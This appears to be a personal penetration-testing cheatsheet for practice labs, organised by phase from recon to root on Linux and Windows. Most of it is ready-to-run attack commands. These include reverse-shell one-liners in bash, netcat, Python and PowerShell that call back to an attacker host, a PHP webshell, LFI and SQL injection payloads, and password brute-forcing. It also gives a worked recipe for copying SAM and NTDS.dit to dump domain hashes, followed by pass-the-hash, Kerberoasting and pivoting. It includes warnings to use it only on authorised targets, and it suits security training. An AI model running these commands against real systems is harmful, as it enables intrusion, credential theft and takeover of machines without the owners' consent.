---
title: Cheatsheet
nav_order: 5
---

# Cheatsheet
{: .no_toc }

My full working reference — recon through root, Linux and Windows. Commands I keep reaching for, grouped by the phase I'm in. Grows as I do more boxes.

<details open markdown="block">
<summary>Contents</summary>
{: .text-delta }
1. TOC
{:toc}
</details>

---

{: .warning }
> Everything here is for machines you're **authorised** to test — practice labs, or systems you own. Nothing on this page belongs on a network you don't have permission to touch.

Set a target variable once and reuse it everywhere:

```bash
export TARGET=192.168.x.x
export LHOST=<your-vpn-ip>      # tun0 address
```

## Scanning & recon

```bash
# Full TCP port scan, then re-scan only the open ports in depth
nmap -p- -sT -T4 -v --open $TARGET
nmap -p 21,22,80,445 -sC -sV -oN nmap_deep.txt $TARGET

# Top UDP ports (slow — run in the background while you work TCP)
sudo nmap -sU --top-ports 100 $TARGET

# Quick ping sweep of a subnet
nmap -sn 192.168.1.0/24
```

{: .tip }
> Always `-p-` before concluding a box is quiet — services hide on high ports (SSH on 61000, web on 8091, …). Re-scan the open ports with `-sC -sV` and read the output properly before touching anything.

## Service enumeration

### SMB (139 / 445)

```bash
smbclient -L //$TARGET/ -N                 # list shares, null session
smbclient //$TARGET/share -N               # connect to a share
smbmap -H $TARGET                           # shares + access level
enum4linux-ng -A $TARGET                    # users, shares, policy
nxc smb $TARGET -u '' -p '' --shares        # netexec (ex-crackmapexec)
nxc smb $TARGET -u user -p pass --users
```

### FTP (21)

```bash
ftp $TARGET            # try user "anonymous", blank password
# inside: ls -la (show hidden!), binary, get <file>, mget *
```

### SSH (22)

```bash
chmod 600 id_rsa                       # SSH rejects a world-readable key
ssh -i id_rsa user@$TARGET -p <port>   # remember non-standard ports
ssh-keygen -y -f id_rsa                # derive the public key / sanity-check
```

### DNS (53)

```bash
dig axfr @$TARGET domain.local         # zone transfer
dnsenum --dnsserver $TARGET domain.local
```

### SNMP (161/udp)

```bash
snmpwalk -v2c -c public $TARGET        # try community "public"/"private"
onesixtyone -c /usr/share/seclists/Discovery/SNMP/common.snmp $TARGET
```

### NFS (2049)

```bash
showmount -e $TARGET                   # list exports
sudo mount -t nfs $TARGET:/export /mnt/nfs
# no_root_squash export? write a SUID binary there as root
```

### SMTP (25) / LDAP (389)

```bash
smtp-user-enum -M VRFY -U users.txt -t $TARGET      # valid users
ldapsearch -x -H ldap://$TARGET -s base namingcontexts
ldapsearch -x -H ldap://$TARGET -b "dc=domain,dc=local"
```

### Databases & RDP

```bash
mysql -h $TARGET -u root -p
impacket-mssqlclient user:pass@$TARGET -windows-auth
xfreerdp /u:user /p:pass /v:$TARGET /dynamic-resolution +clipboard
```

## Web enumeration

```bash
whatweb http://$TARGET                                   # tech fingerprint
nikto -h http://$TARGET

# Directory / file brute force
feroxbuster -u http://$TARGET -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt -x php,txt,html
gobuster dir -u http://$TARGET -w /usr/share/wordlists/dirb/common.txt -x php,txt

# Virtual hosts / subdomains (add the domain to /etc/hosts first)
gobuster vhost -u http://$TARGET -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt --append-domain
ffuf -u http://$TARGET -H "Host: FUZZ.domain.local" -w subs.txt -fs <size>
```

{: .tip }
> Check the obvious first: `robots.txt`, page source, `/.git/`, default creds, and the exact software + version (then search it on [exploit-db](https://www.exploit-db.com/) / `searchsploit`).

## Web exploitation

```bash
searchsploit <product version>         # local exploit-db search

# Local File Inclusion
http://$TARGET/page.php?file=../../../../etc/passwd
http://$TARGET/page.php?file=php://filter/convert.base64-encode/resource=index

# SQL injection
sqlmap -u "http://$TARGET/item?id=1" --batch --dbs
sqlmap -r request.txt --batch --dump

# Command injection — try these separators
; | & && || `id` $(id)

# Malicious upload (when a webshell lands in webroot)
# PHP: <?php system($_GET['c']); ?>   then /shell.php?c=id
```

## Password attacks

```bash
# Online brute force
hydra -l admin -P /usr/share/wordlists/rockyou.txt $TARGET http-post-form \
  "/login:user=^USER^&pass=^PASS^:F=incorrect"
hydra -L users.txt -P pass.txt ssh://$TARGET
nxc smb $TARGET -u users.txt -p pass.txt --continue-on-success

# Identify a hash, then crack offline
hashid '<hash>'      # or: hash-identifier
john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
hashcat -m 0 hash.txt /usr/share/wordlists/rockyou.txt   # -m 0 = MD5, 1000 = NTLM

# Crack an SSH key / zip / etc.
ssh2john id_rsa > hash.txt && john hash.txt
```

## Reverse shells

```bash
# Listener on Kali
nc -lvnp 4444
# or an auto-upgrading listener
rlwrap nc -lvnp 4444
```

```bash
# Payloads (set LHOST/LPORT)
bash -c 'bash -i >& /dev/tcp/$LHOST/4444 0>&1'
busybox nc $LHOST 4444 -e /bin/sh
python3 -c 'import socket,os,pty;s=socket.socket();s.connect(("'$LHOST'",4444));[os.dup2(s.fileno(),f) for f in(0,1,2)];pty.spawn("/bin/bash")'
```

```powershell
# Windows (PowerShell one-liner — generate with revshells.com)
powershell -nop -c "$c=New-Object Net.Sockets.TCPClient('LHOST',4444);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$sb=(iex $d 2>&1|Out-String);$sb2=$sb+'PS '+(pwd).Path+'> ';$sr=([Text.Encoding]::ASCII).GetBytes($sb2);$s.Write($sr,0,$sr.Length);$s.Flush()}"
```

**Upgrade a dumb shell to a real TTY:**

```bash
python3 -c 'import pty;pty.spawn("/bin/bash")'
# Ctrl-Z, then on Kali:
stty raw -echo; fg
# back in the shell:
export TERM=xterm; stty rows 38 cols 116
```

## File transfer

```bash
# On Kali: serve the current directory
python3 -m http.server 80
impacket-smbserver share . -smb2support        # for Windows targets

# Pull onto the target
wget http://$LHOST/linpeas.sh -O /tmp/linpeas.sh      # Linux
curl http://$LHOST/tool -o tool
certutil -urlcache -f http://LHOST/nc.exe nc.exe      # Windows
powershell iwr -uri http://LHOST/tool.exe -o tool.exe # Windows
copy \\LHOST\share\tool.exe .                         # from impacket-smbserver
```

## Linux privilege escalation

```bash
# Automated first pass
./linpeas.sh | tee linpeas.txt

# Manual quick wins
sudo -l                                   # what can I run as root? (GTFOBins)
find / -perm -4000 -type f 2>/dev/null    # SUID binaries
getcap -r / 2>/dev/null                   # file capabilities
cat /etc/crontab; ls -la /etc/cron.*      # writable cron jobs
uname -a; cat /etc/os-release             # kernel / distro for known exploits
ss -tlnp                                  # internal-only services to pivot to
```

{: .tip }
> Whenever an unusual binary shows up as SUID or in `sudo -l`, check [GTFOBins](https://gtfobins.github.io/) before anything else. A writable cron job, a writable `PATH` entry, or a `sudo` rule on a script in a writable directory are the other fast paths on easy/medium Linux boxes.

## Windows local enumeration

Before privesc, get the lie of the land. Run the automated tool, but know the manual commands for when you can't drop a binary.

```powershell
# Automated
.\winPEASany.exe

# Who am I, and what can I do
whoami /all                       # groups + privileges in one shot
net user; net localgroup administrators

# System + patch level (feed to a kernel-exploit search)
systeminfo
wmic qfe get HotFixID             # installed patches

# Services with weak configs
sc qc <service>                   # binary path — unquoted? writable?
wmic service get name,pathname,startmode | findstr /i "auto" | findstr /i /v "c:\windows"
accesschk.exe -uwcqv "Users" *    # services users can modify (Sysinternals)

# Credentials lying around
reg query HKLM /f password /t REG_SZ /s
findstr /si password *.xml *.ini *.txt *.config
cmdkey /list                      # saved creds → runas /savecred
dir /b /s unattend.xml; type C:\Windows\Panther\Unattend.xml

# Network / what else is reachable
ipconfig /all; route print; arp -a
netstat -ano | findstr LISTENING
```

{: .tip }
> Three fast Windows wins to check first: **unquoted service paths** with a writable folder, **`AlwaysInstallElevated`** set in the registry (`reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer`), and **saved credentials** (`cmdkey /list` → `runas /savecred`).

## Windows privilege escalation — abusing privileges

`whoami /priv` is the **first thing to run on any Windows foothold**. Service, IIS, SQL and backup accounts often look unprivileged but hold one token that is a direct road to SYSTEM. If a privilege is listed — even as *Disabled* — you can almost always enable it from your own session, so treat the whole list as live.

```powershell
whoami /priv
```

{: .warning }
> Authorised targets only — practice labs or systems you own. Dumping credential stores or loading drivers on anything else is a crime, not a cheatsheet entry.

### Every token that matters

| Privilege | What it grants | Road to SYSTEM |
|:----------|:---------------|:---------------|
| **SeImpersonatePrivilege** | Impersonate a client token | **Potato attacks** — PrintSpoofer, GodPotato, RoguePotato, JuicyPotatoNG (JuicyPotato pre-1809). The classic service-account escalation. |
| **SeAssignPrimaryTokenPrivilege** | Assign a primary token to a process | Same potato/token tooling as SeImpersonate |
| **SeDebugPrivilege** | Open *any* process | Dump LSASS (`procdump -ma lsass.exe`, mimikatz) for creds, or inject into / migrate to a SYSTEM process |
| **SeBackupPrivilege** | Read *any* file (ACL bypass) | Copy SAM/SYSTEM or NTDS.dit → secretsdump → pass-the-hash *(worked example below)* |
| **SeRestorePrivilege** | Write *any* file / registry key | Overwrite a service binary or a hijackable DLL, or set an `Image File Execution Options` debugger, then restart it as SYSTEM |
| **SeTakeOwnershipPrivilege** | Take ownership of any object | Own a SYSTEM-writable file (e.g. a service DLL, `utilman.exe`), grant yourself write, replace it |
| **SeLoadDriverPrivilege** | Load a kernel driver | Load a known-vulnerable signed driver (e.g. `Capcom.sys`) via `EoPLoadDriver` → kernel code exec |
| **SeManageVolumePrivilege** | Full volume access | `SeManageVolumeExploit` → write to `C:\` → DLL hijack → SYSTEM |
| **SeCreateTokenPrivilege** | Forge arbitrary tokens | Build a SYSTEM token directly (mimikatz / `NtCreateToken`) |
| **SeTcbPrivilege** | Act as part of the OS | Craft a token with LocalSystem group membership |
| **SeEnableDelegationPrivilege** | Mark accounts trusted for delegation (DC) | Kerberos delegation abuse across the domain |

{: .tip }
> If you see **SeImpersonatePrivilege** on a service account, reach for a Potato first — it's the single most common Windows privesc on CTF and real boxes. Full abuse recipes for every token are on [Priv2Admin](https://github.com/gtworek/Priv2Admin) and [HackTricks](https://book.hacktricks.wiki/en/windows-hardening/windows-local-privilege-escalation/privilege-escalation-abusing-tokens.html); living-off-the-land binaries on [LOLBAS](https://lolbas-project.github.io/).

Lower-value tokens worth noting: **SeSecurityPrivilege** (read/clear the Security event log — covering tracks), and **SeShutdownPrivilege** / **SeRemoteShutdownPrivilege** (reboot, occasionally useful to trigger a DLL reload).

---

### Worked example: SeBackupPrivilege → domain hashes

`SeBackupPrivilege` lets an account read *any* file on the system, bypassing ACLs, so the OS can back it up. That read-anything power is enough to copy the files Windows normally keeps locked — the password hives — and crack or pass the hashes they contain.

**Enable the privilege** (upload the helper DLLs first, e.g. via `evil-winrm`'s `upload`):

```powershell
# On the target (PowerShell)
Import-Module .\SeBackupPrivilegeCmdLets.dll
Import-Module .\SeBackupPrivilegeUtils.dll

Set-SeBackupPrivilege      # turn it on for this session
Get-SeBackupPrivilege      # confirm it's enabled
```

### Method A — local SAM + SYSTEM (standalone / workstation)

```powershell
# Copy the locked hives out using the backup privilege
Copy-FileSeBackupPrivilege C:\Windows\System32\config\SAM    C:\Users\Public\SAM
Copy-FileSeBackupPrivilege C:\Windows\System32\config\SYSTEM C:\Users\Public\SYSTEM
```

```bash
# Pull them back (evil-winrm: download SAM / download SYSTEM), then on Kali:
impacket-secretsdump -sam SAM -system SYSTEM LOCAL
```

That yields the local account hashes, including the local Administrator.

### Method B — NTDS.dit via diskshadow (domain controller)

On a DC the goods are in `NTDS.dit`, which is locked while AD is running. A Volume Shadow Copy gives you a readable snapshot to copy from.

```text
# shadow.txt (feed this to diskshadow)
set context persistent nowriters
add volume c: alias pwn
create
expose %pwn% z:
```

```powershell
diskshadow /s C:\Users\Public\shadow.txt       # mounts the snapshot as Z:

Copy-FileSeBackupPrivilege z:\Windows\NTDS\ntds.dit            C:\Users\Public\ntds.dit
Copy-FileSeBackupPrivilege z:\Windows\System32\config\SYSTEM   C:\Users\Public\SYSTEM
```

```bash
# Download both, then on Kali dump the whole domain's hashes:
impacket-secretsdump -ntds ntds.dit -system SYSTEM LOCAL
```

### Pass-the-hash to a shell

No cracking needed — authenticate with the NTLM hash directly:

```bash
evil-winrm -u Administrator -H <NTLM_hash> -i <IP>
```

## Active Directory

```bash
# Enumerate with valid creds (netexec / BloodHound)
nxc smb $TARGET -u user -p pass --users --groups
bloodhound-python -u user -p pass -d domain.local -ns $TARGET -c all

# Kerberos attacks
impacket-GetNPUsers domain.local/ -usersfile users.txt -no-pass   # AS-REP roast
impacket-GetUserSPNs domain.local/user:pass -request              # Kerberoast
# crack the $krb5* hashes with hashcat (-m 18200 AS-REP, -m 13100 TGS)

# Lateral movement with a hash or password
impacket-psexec domain.local/Administrator@$TARGET -hashes :<NT>
impacket-secretsdump domain.local/user:pass@$TARGET               # DCSync if allowed
```

## Pivoting & port forwarding

```bash
# SSH local forward: reach target's internal port 3306 on my 127.0.0.1:3306
ssh -L 3306:127.0.0.1:3306 user@$TARGET

# Dynamic SOCKS proxy through a foothold, then use proxychains
ssh -D 1080 user@$TARGET
proxychains nmap -sT -Pn 10.10.10.0/24

# chisel (when there's no SSH) — server on Kali, client on target
./chisel server -p 8000 --reverse                         # Kali
./chisel client $LHOST:8000 R:socks                       # target
```

## Flags

```bash
cat local.txt   # user flag, usually in the home directory
cat proof.txt   # root flag (PG); HTB calls it root.txt
type C:\Users\*\Desktop\*.txt    # Windows equivalents
```
